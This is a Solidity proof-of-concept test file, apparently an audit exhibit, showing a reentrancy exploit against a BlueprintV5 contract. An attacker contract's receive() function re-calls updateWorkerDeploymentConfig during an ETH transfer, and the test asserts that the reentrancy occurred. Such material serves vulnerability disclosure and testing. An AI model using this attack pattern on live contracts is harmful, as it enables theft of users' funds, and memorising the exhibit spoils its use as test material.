// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../../src/BlueprintV5.sol";

contract Attacker_9114_L09_r2 {
    BlueprintV5 public bp;
    MockERC20 public token;
    bytes32 public projectId;
    bytes32 public requestID;
    bool public reentered;

    constructor(BlueprintV5 _bp, MockERC20 _token) {
        bp = _bp;
        token = _token;
        token.approve(address(_bp), type(uint256).max);
    }

    function createAgent(bytes32 _projectId) external {
        projectId = _projectId;
        bp.createAgentWithToken(_projectId, "proposal", address(0), "url", address(token));
    }

    function attack(bytes32 _requestID) external payable {
        requestID = _requestID;
        bp.userTopUp(address(token), 100e18);
        (bool ok,) = address(bp).call{value: msg.value}(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
                address(token), projectId, requestID, "config"
            )
        );
        ok;
    }

    receive() external payable {
        bp.updateWorkerDeploymentConfig(address(token), projectId, requestID, "reentrant");
        reentered = true;
    }
}

contract Exploit_9114_L09_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        Attacker_9114_L09_r2 attacker = new Attacker_9114_L09_r2(blueprint, mockToken);
        _attacker(address(attacker));

        mockToken.mint(address(attacker), 1000e18);

        bytes32 pid = bytes32(uint256(0x1234));
        attacker.createAgent(pid);

        bytes32 reqId = blueprint.getLatestDeploymentRequestID(address(attacker));

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, reqId);

        vm.deal(address(attacker), 2 ether);
        attacker.attack{value: 2 ether}(reqId);

        assertTrue(attacker.reentered(), "reentrancy did not occur");
    }
}
